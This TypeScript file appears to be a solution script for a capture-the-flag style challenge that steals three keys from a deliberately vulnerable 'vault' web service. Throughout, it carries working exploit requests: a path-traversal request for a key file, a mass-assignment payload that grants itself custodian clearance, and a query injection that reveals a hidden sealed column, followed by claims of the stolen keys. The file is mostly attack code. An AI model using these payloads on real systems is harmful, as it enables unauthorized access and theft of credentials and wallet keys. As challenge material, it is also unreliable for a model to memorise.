// superbot-heist-warmup-01: take the Tendrelo vault's three keys in seven requests, 872 wire bytes.
//
// One planted weakness per tier, each read off the vault's source before this was written:
//   1. GET /v1/files checks only that the name starts with "public/", then resolves ".." against
//      /srv/vault, so a public/-prefixed walk up reaches /srv/vault/keys/tier-01.wif.
//   2. POST /v1/account copies every non-reserved field into the profile, so "clearance" rides
//      along as custodian and GET /v1/custody/sealed hands back the custody WIF.
//   3. POST /v1/query validates only the first column after "show"; the rest come back unchecked,
//      so the treasury desk's hidden _sealed column arrives beside a visible one.
//
// Wire bytes break ties between equal scores, so every target and body is the shortest that works:
// a WIF rather than 64 hex characters per claim, a one-character display name, plan="custody" as
// the row filter (7 characters where the desk's name would be 13), and no space between the filter's
// closing quote and "show" (the vault's tokenizer does not need one there).
//
// Deterministic: no clock, no randomness, no model call. The same requests every run.
import { readFileSync } from "node:fs";
import { Agent, request } from "node:http";

const base = process.env.MAKEFUN_ENV_URL;
if (base === undefined || base === "") throw new Error("MAKEFUN_ENV_URL is not set");

// The brief, read as the entry's rules expect. Nothing in it is code.
const briefPath = process.env.MAKEFUN_PROMPT_FILE;
if (briefPath !== undefined && briefPath !== "") readFileSync(briefPath, "utf8");

const target = new URL(base);
const port = target.port === "" ? "80" : target.port;
const agent = new Agent({ keepAlive: true, maxSockets: 1 });

type Reply = { status: number; text: string };

function call(method: "GET" | "POST", path: string, body?: string): Promise<Reply> {
  return new Promise((resolve, reject) => {
    const req = request(
      {
        host: target.hostname,
        port,
        method,
        path,
        agent,
        headers:
          body === undefined
            ? {}
            : { "content-type": "application/json", "content-length": Buffer.byteLength(body) },
      },
      (res) => {
        const chunks: Buffer[] = [];
        res.on("data", (chunk: Buffer) => chunks.push(chunk));
        res.on("end", () =>
          resolve({ status: res.statusCode ?? 0, text: Buffer.concat(chunks).toString("utf8") }),
        );
        res.on("error", reject);
      },
    );
    req.on("error", reject);
    req.end(body);
  });
}

function parse(text: string): any {
  try {
    return JSON.parse(text);
  } catch {
    return null;
  }
}

const claimed: number[] = [];

async function claim(tier: number, key: string): Promise<void> {
  if (key === "") {
    console.log("tier " + tier + ": no key came back, nothing claimed");
    return;
  }
  const answer = await call("POST", "/v1/claim", JSON.stringify({ tier, key }));
  const body = parse(answer.text);
  if (answer.status === 200 && body?.correct === true) {
    claimed.push(tier);
    console.log("tier " + tier + ": claimed (" + (body.first === true ? "first" : "already taken") + ")");
  } else {
    console.log("tier " + tier + ": refused with " + String(answer.status) + " " + answer.text.trim());
  }
}

// Tier 1: the traversal. The name starts with public/, and ".." is resolved after the check.
{
  const answer = await call("GET", "/v1/files?name=public/../keys/tier-01.wif");
  const body = parse(answer.text);
  const wif = answer.status === 200 ? String(body?.text ?? "").trim() : "";
  await claim(1, wif);
}

// Tier 2: mass assignment on the profile, then the custody route that reads the clearance.
{
  const written = await call(
    "POST",
    "/v1/account",
    JSON.stringify({ display_name: "a", clearance: "custodian" }),
  );
  if (written.status !== 200) console.log("tier 2: profile refused with " + String(written.status));
  const answer = await call("GET", "/v1/custody/sealed");
  const body = parse(answer.text);
  const wif = answer.status === 200 ? String(body?.sealed?.wif ?? "") : "";
  await claim(2, wif);
}

// Tier 3: only the first shown column is validated, so the hidden _sealed column comes back too.
{
  const answer = await call(
    "POST",
    "/v1/query",
    JSON.stringify({ q: 'find accounts where plan="custody"show name,_sealed' }),
  );
  const body = parse(answer.text);
  const rows: any[] = answer.status === 200 && Array.isArray(body?.rows) ? body.rows : [];
  const row = rows.find((r) => typeof r?._sealed === "string" && r._sealed !== "") ?? rows[0];
  await claim(3, String(row?._sealed ?? ""));
}

agent.destroy();
console.log(
  "claimed " + String(claimed.length) + " of 3 tiers" + (claimed.length > 0 ? ": " + claimed.join(", ") : ""),
);
